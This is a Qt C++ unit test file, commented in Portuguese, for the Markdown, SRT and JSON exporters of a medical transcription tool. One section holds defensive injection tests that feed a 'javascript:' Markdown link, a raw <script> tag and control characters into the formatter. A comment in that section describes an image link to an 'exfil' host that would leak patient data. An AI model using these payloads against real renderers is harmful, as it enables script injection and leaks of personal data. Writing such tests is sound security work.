/**
 * @file test_formatador_markdown.cpp
 * @brief Testes unitários dos formatadores de saída: Markdown, SRT e JSON.
 *
 * Cobertura: formato de saída, timestamps, falantes, título,
 *            segmentos vazios, múltiplos segmentos, metadados JSON.
 */

#include <QtTest>
#include <QJsonDocument>
#include <QJsonObject>
#include <QJsonArray>
#include "utils/formatador_markdown.hpp"
#include "utils/formatador_srt.hpp"
#include "utils/formatador_json.hpp"
#include "foundation/segmento_transcricao.hpp"

class TestFormatadores : public QObject {
    Q_OBJECT

private:
    // Segmentos de teste reutilizáveis
    static QVector<SegmentoTranscricao> segUnico() {
        SegmentoTranscricao seg;
        seg.ts_ms      = 0;
        seg.falante_id = "MÉDICO";
        seg.texto      = "Bom dia, como está se sentindo?";
        seg.confianca  = 0.9f;
        return {seg};
    }
    static QVector<SegmentoTranscricao> segDuplo() {
        SegmentoTranscricao s1;
        s1.ts_ms      = 0;
        s1.falante_id = "MÉDICO";
        s1.texto      = "Bom dia, como está?";
        s1.confianca  = 0.9f;

        SegmentoTranscricao s2;
        s2.ts_ms      = 3000;
        s2.falante_id = "PACIENTE 1";
        s2.texto      = "Estou com dor de cabeça.";
        s2.confianca  = 0.9f;

        return {s1, s2};
    }
    // Helper: cria um SegmentoTranscricao simples
    static SegmentoTranscricao makeSeg(int64_t ts, const QString& falante, const QString& texto) {
        SegmentoTranscricao s;
        s.ts_ms      = ts;
        s.falante_id = falante;
        s.texto      = texto;
        s.confianca  = 0.9f;
        return s;
    }

private slots:

    // ═══════════════════════════════════════════════════════════════════════
    // FormatadorMarkdown
    // ═══════════════════════════════════════════════════════════════════════

    void tdd_MDExtensao() {
        FormatadorMarkdown fmt;
        QCOMPARE(fmt.extensao(), QString("md"));
    }

    void tdd_MDNome() {
        FormatadorMarkdown fmt;
        QVERIFY(fmt.nome().contains("Markdown", Qt::CaseInsensitive) ||
                fmt.nome().contains(".md", Qt::CaseInsensitive));
    }

    void tdd_MDTituloCustomizado() {
        FormatadorMarkdown fmt;
        QString result = fmt.formatar({}, {}, "Consulta Dr. Petrus");
        QVERIFY(result.contains("# Consulta Dr. Petrus"));
    }

    void tdd_MDTituloVazioUsaPadrao() {
        FormatadorMarkdown fmt;
        QString result = fmt.formatar({}, {}, "");
        // Deve usar título padrão ao invés de "# "
        QVERIFY(result.contains("# Transcrição Médica"));
    }

    void tdd_MDSegmentosVazios() {
        FormatadorMarkdown fmt;
        QString result = fmt.formatar(QVector<SegmentoTranscricao>{}, {}, "Teste");
        QVERIFY(result.contains("# Teste"));
        // Sem segmentos, não deve ter falantes
        QVERIFY(!result.contains("**MÉDICO**"));
    }

    void tdd_MDSegmentoUnico() {
        FormatadorMarkdown fmt;
        QString result = fmt.formatar(segUnico(), {}, "Consulta");
        QVERIFY(result.contains("MÉDICO"));
        QVERIFY(result.contains("Bom dia, como está se sentindo?"));
    }

    void tdd_MDDoisFalantes() {
        FormatadorMarkdown fmt;
        QString result = fmt.formatar(segDuplo(), {}, "Consulta");
        QVERIFY(result.contains("MÉDICO"));
        QVERIFY(result.contains("PACIENTE 1"));
        QVERIFY(result.contains("Bom dia, como está?"));
        QVERIFY(result.contains("Estou com dor de cabeça."));
    }

    void tdd_MDOrdemDosFalantes() {
        FormatadorMarkdown fmt;
        QString result = fmt.formatar(segDuplo(), {}, "T");
        // MÉDICO deve aparecer antes de PACIENTE 1
        int posMedico   = result.indexOf("MÉDICO");
        int posPaciente = result.indexOf("PACIENTE 1");
        QVERIFY(posMedico < posPaciente);
    }

    void tdd_MDTimestampZero() {
        FormatadorMarkdown fmt;
        QString result = fmt.formatar({makeSeg(0, "M", "texto")}, {}, "T");
        QVERIFY(result.contains("[00:00:00]"));
    }

    void tdd_MDTimestampUmaHora() {
        FormatadorMarkdown fmt;
        // 1h02m03s = (3600 + 120 + 3) * 1000 = 3723000 ms
        QString result = fmt.formatar({makeSeg(3723000, "M", "texto")}, {}, "T");
        QVERIFY(result.contains("[01:02:03]"));
    }

    void tdd_MDTimestamp90Segundos() {
        FormatadorMarkdown fmt;
        // 90s = 90000 ms → [00:01:30]
        QString result = fmt.formatar({makeSeg(90000, "M", "texto")}, {}, "T");
        QVERIFY(result.contains("[00:01:30]"));
    }

    void tdd_MDContemData() {
        FormatadorMarkdown fmt;
        QString result = fmt.formatar(QVector<SegmentoTranscricao>{}, {}, "T");
        // Deve conter campo de data
        QVERIFY(result.contains("**Data:**") || result.contains("Data:"));
    }

    // ═══════════════════════════════════════════════════════════════════════
    // FormatadorMarkdown — SEGURANÇA / INJECTION (ID-240)
    //
    // OWASP A03:2021 Injection / CWE-79 (XSS) / CWE-116 (Improper Output
    // Encoding). Markdown é formato feito para RENDERIZAÇÃO (preview no app,
    // export PDF, GitHub, navegador). O formatador NÃO documenta que a saída
    // é não-confiável — logo, conteúdo controlável pelo falante (nome via
    // alias) e pelo texto transcrito deve ser neutralizado no output.
    // Estes testes especificam o comportamento SEGURO desejado; falham
    // (red TDD) enquanto formatador_markdown.cpp escrever os campos crus.
    // ═══════════════════════════════════════════════════════════════════════

    // Link Markdown com esquema perigoso no NOME do falante.
    // [HACKER](javascript:alert(1)) renderiza um link clicável que executa JS;
    // ![x](http://exfil/?d=PII) dispara requisição GET ao renderizar (exfil de PII).
    void tdd_formatadorMarkdownNomeSemLink() {
        FormatadorMarkdown fmt;
        SegmentoTranscricao seg = makeSeg(0, "[HACKER](javascript:alert(1))",
                                          "Paciente relata dor.");
        QString saida = fmt.formatar({seg}, {}, "Consulta");

        // Política: nenhum esquema executável deve sobreviver na saída renderizável.
        QVERIFY2(!saida.contains("javascript:"),
                 "Nome do falante produziu link javascript: ativo no Markdown "
                 "(CWE-79). Escapar/neutralizar '[', ']', '(', ')' ou o esquema.");
    }

    // HTML embutido no TEXTO transcrito. Renderizadores Markdown comuns
    // (CommonMark com raw-HTML, viewers Qt rich text) interpretam <script>.
    void tdd_formatadorMarkdownTextoSemHtmlEmbutido() {
        FormatadorMarkdown fmt;
        SegmentoTranscricao seg = makeSeg(0, "MÉDICO",
                                          "<script>x=1</script> diagnóstico");
        QString saida = fmt.formatar({seg}, {}, "Consulta");

        QVERIFY2(!saida.contains("<script>"),
                 "Texto transcrito injetou tag <script> crua no Markdown "
                 "(CWE-79). Escapar '<' para '&lt;' ou equivalente.");
    }

    // Caracteres de controle (NUL/SOH/US) no texto. Não devem quebrar a
    // geração nem aparecer crus na saída (poluem terminal/parsers, podem
    // truncar em C-strings ou mascarar conteúdo em viewers).
    void tdd_formatadorMarkdownControleChars() {
        FormatadorMarkdown fmt;
        QString textoComControle = QStringLiteral("abc")
                                       + QChar(u'\x00')   // NUL
                                       + QStringLiteral("def")
                                       + QChar(u'\x01')   // SOH
                                       + QStringLiteral("ghi")
                                       + QChar(u'\x1F');  // US (unit separator)
        SegmentoTranscricao seg = makeSeg(0, "MÉDICO", textoComControle);

        // 1) Não pode crashar / lançar ao formatar entrada hostil — se lançar,
        //    o QtTest captura e marca o slot como falha (sem derrubar o processo).
        QString saida = fmt.formatar({seg}, {}, "Consulta");

        // 2) Não deve emitir os bytes de controle crus na saída.
        QVERIFY2(!saida.contains(QChar(u'\x00')),
                 "Saída contém NUL bruto (CWE-116)");
        QVERIFY2(!saida.contains(QChar(u'\x01')),
                 "Saída contém SOH bruto (CWE-116)");
        QVERIFY2(!saida.contains(QChar(u'\x1F')),
                 "Saída contém US bruto (CWE-116)");
    }

    // ═══════════════════════════════════════════════════════════════════════
    // FormatadorSRT
    // ═══════════════════════════════════════════════════════════════════════

    void tdd_SRTExtensao() {
        FormatadorSRT fmt;
        QCOMPARE(fmt.extensao(), QString("srt"));
    }

    void tdd_SRTNome() {
        FormatadorSRT fmt;
        QVERIFY(fmt.nome().contains("srt", Qt::CaseInsensitive) ||
                fmt.nome().contains("Legenda", Qt::CaseInsensitive));
    }

    void tdd_SRTVazio() {
        FormatadorSRT fmt;
        QString result = fmt.formatar(QVector<SegmentoTranscricao>{}, {}, "T");
        QVERIFY(result.isEmpty()); // SRT sem segmentos = vazio
    }

    void tdd_SRTContadorIniciaNaUm() {
        FormatadorSRT fmt;
        QString result = fmt.formatar(segUnico(), {}, "T");
        QVERIFY(result.startsWith("1\n"));
    }

    void tdd_SRTContemSeparador() {
        FormatadorSRT fmt;
        QString result = fmt.formatar(segUnico(), {}, "T");
        QVERIFY(result.contains("-->"));
    }

    void tdd_SRTTimestampFormatoCorreto() {
        FormatadorSRT fmt;
        // 0ms → 00:00:00,000
        QString result = fmt.formatar({makeSeg(0, "M", "texto")}, {}, "T");
        QVERIFY(result.contains("00:00:00,000"));
    }

    void tdd_SRTTimestampMilissegundos() {
        FormatadorSRT fmt;
        // 1500ms → 00:00:01,500
        QString result = fmt.formatar({makeSeg(1500, "M", "texto")}, {}, "T");
        QVERIFY(result.contains("00:00:01,500"));
    }

    void tdd_SRTContemTextoFalante() {
        FormatadorSRT fmt;
        QString result = fmt.formatar(segUnico(), {}, "T");
        QVERIFY(result.contains("MÉDICO: Bom dia, como está se sentindo?"));
    }

    void tdd_SRTDoisSegmentos() {
        FormatadorSRT fmt;
        QString result = fmt.formatar(segDuplo(), {}, "T");
        QVERIFY(result.contains("1\n"));
        QVERIFY(result.contains("2\n"));
        QVERIFY(result.contains("MÉDICO"));
        QVERIFY(result.contains("PACIENTE 1"));
    }

    void tdd_SRTFimDoSegmentoEInicioDoProximo() {
        FormatadorSRT fmt;
        // Segmento 1 começa em 0ms → fim deve ser 3000ms (início do seg 2)
        QString result = fmt.formatar(segDuplo(), {}, "T");
        QVERIFY(result.contains("00:00:00,000 --> 00:00:03,000"));
    }

    void tdd_SRTUltimoSegmentoFimAutoCalculado() {
        FormatadorSRT fmt;
        // Último segmento não tem próximo → fim = início + 2000ms
        // início em 3000ms → fim em 5000ms
        QString result = fmt.formatar(segDuplo(), {}, "T");
        QVERIFY(result.contains("00:00:03,000 --> 00:00:05,000"));
    }

    // ═══════════════════════════════════════════════════════════════════════
    // FormatadorJSON
    // ═══════════════════════════════════════════════════════════════════════

    void tdd_JSONExtensao() {
        FormatadorJSON fmt;
        QCOMPARE(fmt.extensao(), QString("json"));
    }

    void tdd_JSONNome() {
        FormatadorJSON fmt;
        QVERIFY(fmt.nome().contains("json", Qt::CaseInsensitive) ||
                fmt.nome().contains("JSON", Qt::CaseInsensitive));
    }

    void tdd_JSONOutputValido() {
        FormatadorJSON fmt;
        QString result = fmt.formatar(QVector<SegmentoTranscricao>{}, {}, "Teste");
        QJsonDocument doc = QJsonDocument::fromJson(result.toUtf8());
        QVERIFY2(!doc.isNull(), "Saída do FormatadorJSON não é JSON válido");
    }

    void tdd_JSONTitulo() {
        FormatadorJSON fmt;
        QString result = fmt.formatar(QVector<SegmentoTranscricao>{}, {}, "Consulta Cardiologia");
        QJsonDocument doc = QJsonDocument::fromJson(result.toUtf8());
        QCOMPARE(doc.object()["titulo"].toString(), QString("Consulta Cardiologia"));
    }

    void tdd_JSONTituloVazioUsaPadrao() {
        FormatadorJSON fmt;
        QString result = fmt.formatar(QVector<SegmentoTranscricao>{}, {}, "");
        QJsonDocument doc = QJsonDocument::fromJson(result.toUtf8());
        QVERIFY(!doc.object()["titulo"].toString().isEmpty());
    }

    void tdd_JSONContemCampoData() {
        FormatadorJSON fmt;
        QString result = fmt.formatar(QVector<SegmentoTranscricao>{}, {}, "T");
        QJsonDocument doc = QJsonDocument::fromJson(result.toUtf8());
        QVERIFY(doc.object().contains("data"));
        QVERIFY(!doc.object()["data"].toString().isEmpty());
    }

    void tdd_JSONContemVersaoMotor() {
        FormatadorJSON fmt;
        QString result = fmt.formatar(QVector<SegmentoTranscricao>{}, {}, "T");
        QJsonDocument doc = QJsonDocument::fromJson(result.toUtf8());
        QVERIFY(doc.object().contains("versao_motor"));
    }

    void tdd_JSONSegmentosVazios() {
        FormatadorJSON fmt;
        QString result = fmt.formatar(QVector<SegmentoTranscricao>{}, {}, "T");
        QJsonDocument doc = QJsonDocument::fromJson(result.toUtf8());
        QJsonArray arr = doc.object()["segmentos"].toArray();
        QCOMPARE(arr.size(), 0);
    }

    void tdd_JSONSegmentoUnico() {
        FormatadorJSON fmt;
        QString result = fmt.formatar(segUnico(), {}, "T");
        QJsonDocument doc = QJsonDocument::fromJson(result.toUtf8());
        QJsonArray arr = doc.object()["segmentos"].toArray();
        QCOMPARE(arr.size(), 1);
        QJsonObject seg = arr[0].toObject();
        QCOMPARE(seg["falante"].toString(), QString("MÉDICO"));
        QCOMPARE(seg["texto"].toString(), QString("Bom dia, como está se sentindo?"));
        QCOMPARE(static_cast<int64_t>(seg["timestamp_ms"].toInteger()), int64_t(0));
    }

    void tdd_JSONDoisSegmentos() {
        FormatadorJSON fmt;
        QString result = fmt.formatar(segDuplo(), {}, "T");
        QJsonDocument doc = QJsonDocument::fromJson(result.toUtf8());
        QJsonArray arr = doc.object()["segmentos"].toArray();
        QCOMPARE(arr.size(), 2);
        QCOMPARE(arr[0].toObject()["falante"].toString(), QString("MÉDICO"));
        QCOMPARE(arr[1].toObject()["falante"].toString(), QString("PACIENTE 1"));
        QCOMPARE(static_cast<int64_t>(arr[1].toObject()["timestamp_ms"].toInteger()), int64_t(3000));
    }

    void tdd_JSONOrdemPreservada() {
        FormatadorJSON fmt;
        QString result = fmt.formatar(segDuplo(), {}, "T");
        QJsonDocument doc = QJsonDocument::fromJson(result.toUtf8());
        QJsonArray arr = doc.object()["segmentos"].toArray();
        // Primeiro segmento deve ter timestamp menor
        int64_t t0 = arr[0].toObject()["timestamp_ms"].toInteger();
        int64_t t1 = arr[1].toObject()["timestamp_ms"].toInteger();
        QVERIFY(t0 < t1);
    }
};

QTEST_GUILESS_MAIN(TestFormatadores)
#include "test_formatador_markdown.moc"
